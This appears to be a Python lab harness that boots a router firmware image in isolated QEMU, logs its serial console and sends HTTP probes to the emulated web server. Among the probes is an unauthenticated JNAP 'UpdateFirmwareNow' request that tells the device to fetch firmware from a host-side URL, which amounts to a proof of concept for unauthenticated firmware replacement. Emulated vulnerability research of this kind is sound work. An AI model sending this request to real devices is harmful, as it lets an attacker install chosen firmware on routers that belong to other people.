"""Boot the lab initramfs once (full-system QEMU, diskless), capture the serial
console, send HTTP probes to the firmware's own lighttpd over 127.0.0.1, stop.

Env: WORK (scratch dir holding <tag>.cpio, receives <tag>/ evidence), KDIR
     SMP   vCPUs (default 4)
     HOLD  seconds to keep the VM alive after the PoC finished, with the serial
           console on the Unix socket <WORK>/<tag>/serial.sock (interactive
           root shell; serial_cmd.py) - default 0 = stop immediately
argv[1] tag (run1 ...), argv[2] RAM in MiB (default 900)
"""
import datetime, json, os, re, shlex, signal, socket, subprocess as sp, sys, time
from pathlib import Path

work, kdir = [Path(os.environ[k]) for k in ('WORK', 'KDIR')]
tag = sys.argv[1] if len(sys.argv) > 1 else 'run1'
ram = sys.argv[2] if len(sys.argv) > 2 else '900'
smp = os.environ.get('SMP', '4')
hold = float(os.environ.get('HOLD', '0'))
d = work / tag
d.mkdir(parents=True, exist_ok=True)
vm_name = 'B10-22-poc-' + tag
sock_path = d / 'serial.sock'


def now():
    return datetime.datetime.now().astimezone().isoformat(timespec='seconds')


def abort(*args):
    raise SystemExit(130)


for signum in (signal.SIGHUP, signal.SIGTERM, signal.SIGINT):
    signal.signal(signum, abort)
with socket.socket() as sock:
    sock.bind(('127.0.0.1', 0))
    port = sock.getsockname()[1]

if sock_path.exists():
    sock_path.unlink()
cmd = ['/usr/bin/qemu-system-arm', '-name', vm_name, '-machine', 'virt,highmem=off', '-cpu', 'cortex-a15',
       '-accel', 'tcg', '-m', ram, '-smp', smp, '-no-user-config', '-nodefaults', '-no-reboot', '-display', 'none',
       '-monitor', 'none',
       '-chardev', f'socket,id=ser0,path={sock_path},server=on,wait=off,logfile={d / "console.log"}',
       '-serial', 'chardev:ser0',
       '-kernel', str(kdir / 'vmlinuz-6.1.0-50-armmp'),
       '-initrd', str(work / (tag + '.cpio')),
       '-append', 'console=ttyAMA0,115200 earlycon=pl011,mmio32,0x09000000 rdinit=/lab/init loglevel=7 panic=-1',
       '-netdev', f'user,id=n0,restrict=on,ipv6=off,net=192.168.1.0/24,host=192.168.1.2,hostfwd=tcp:127.0.0.1:{port}-192.168.1.1:80',
       '-device', 'virtio-net-device,netdev=n0,mac=52:54:00:10:22:01']
(d / 'qemu-command.txt').write_text(shlex.join(cmd) + '\n')
serial = d / 'console.log'
serial.write_bytes(b'')                # created before QEMU starts (its chardev logfile)
meta = {'start': now(), 'tag': tag, 'guest': '192.168.1.1', 'host_port': port, 'samples': [], 'milestones': {}}


def save():
    (d / 'run.json').write_text(json.dumps(meta, indent=2) + '\n')


def http(label, method, path, headers=None, body=None):
    """Raw HTTP/1.1 over the forwarded port; keep the wire bytes like `curl -i --raw`."""
    hdr = {'Host': '192.168.1.1', 'Connection': 'close'}
    hdr.update(headers or {})
    if body is not None:
        hdr['Content-Length'] = str(len(body))
    req = (f'{method} {path} HTTP/1.1\r\n' + ''.join(f'{k}: {v}\r\n' for k, v in hdr.items()) + '\r\n').encode() + (body or b'')
    t = now()
    s = socket.create_connection(('127.0.0.1', port), timeout=6)
    out = b''
    try:
        s.sendall(req)
        while True:
            b = s.recv(65536)
            if not b:
                break
            out += b
    except OSError as e:
        err = str(e).encode()
    else:
        err = b''
    finally:
        s.close()
    (d / (label + '.http')).write_bytes(out)
    (d / (label + '.stderr')).write_bytes(err)
    status = out.split(b'\r\n')[0][:100].decode('latin1')
    info = {'time': t, 'label': label, 'request': method + ' ' + path, 'bytes': len(out), 'status': status,
            'error': err.decode('latin1')}
    meta['samples'].append(info)
    save()
    print(json.dumps(info), flush=True)
    return status, out


MARKS = ['Run /lab/init', 'Booting diablo', '+++POC 2 forge', 'fwcc exit code = 2', '+++POC A3', '+++POC B1',
         '+++POC B2', '+++POC B3', '+++POC DONE+++']
seen = set()
web_done = False
first_200 = None
poc_done_at = None
jnap_at = 0.0
n_jnap = 0
with (d / 'qemu.stderr').open('wb') as err:
    proc = sp.Popen(cmd, stdin=sp.DEVNULL, stdout=sp.DEVNULL, stderr=err)
    t0 = time.monotonic()
    try:
        meta['pid'] = proc.pid
        save()
        print(now(), 'pid', proc.pid, 'hostfwd 127.0.0.1:%d -> 192.168.1.1:80' % port, flush=True)
        next_http = 60
        while proc.poll() is None:
            el = time.monotonic() - t0
            b = serial.read_bytes()
            for m in MARKS:
                if m not in seen and m.encode() in b:
                    seen.add(m)
                    meta['milestones'][m] = [round(el, 1), now()]
                    print(now(), 'milestone', repr(m), 'at +%.0fs' % el, flush=True)
            if poc_done_at is None and b'+++POC DONE+++' in b:
                poc_done_at = el
                meta['poc_done_at_s'] = round(el, 1)
            if first_200 is None and el >= next_http and el < 600:
                next_http = el + 6
                try:
                    st, _ = http('root-%d' % int(el), 'GET', '/')
                    if st.startswith('HTTP/1.1 200') or st.startswith('HTTP/1.0 200'):
                        first_200 = round(el, 1)
                        http('upgrade-page', 'GET', '/fwupdate.html')
                        jnap_at = el + float(os.environ.get('JNAP_DELAY', '0'))   # jnapd answers a little later than lighttpd
                except OSError as e:
                    meta['samples'].append({'time': now(), 'request': 'GET /', 'error': str(e)})
            if first_200 is not None and not web_done and el >= jnap_at:
                jnap_at = el + 20
                n_jnap += 1
                st, _ = http('jnap-unauth-%d' % n_jnap, 'POST', '/JNAP/',
                             {'Content-Type': 'application/json; charset=UTF-8',
                              'X-JNAP-Action': 'http://linksys.com/jnap/firmwareupdate/UpdateFirmwareNow'},
                             b'{"updateServerURL":"http://192.168.1.2:8000/FW_MX8500_1.0.11.208938_prod.img"}')
                web_done = bool(st) or n_jnap >= 4
            if poc_done_at is not None and web_done and el - poc_done_at >= hold:
                meta['end_reason'] = 'PoC complete and web probed'
                break
            if os.environ.get('PROBE_ONLY') and web_done:
                meta['end_reason'] = 'HTTP probes complete (probe-only boot)'
                break
            if el > float(os.environ.get('DEADLINE', '900')):
                meta['end_reason'] = 'deadline'
                break
            time.sleep(2)
        else:
            meta['end_reason'] = 'QEMU exit'
    finally:
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=10)
            except sp.TimeoutExpired:
                proc.kill()
                proc.wait()
        meta.setdefault('end_reason', 'driver signal')
        meta.update(end=now(), qemu_exit=proc.returncode, first_http_200_at_s=first_200)
        save()
        print(meta['end'], meta.get('end_reason'), 'qemu exit', proc.returncode, flush=True)
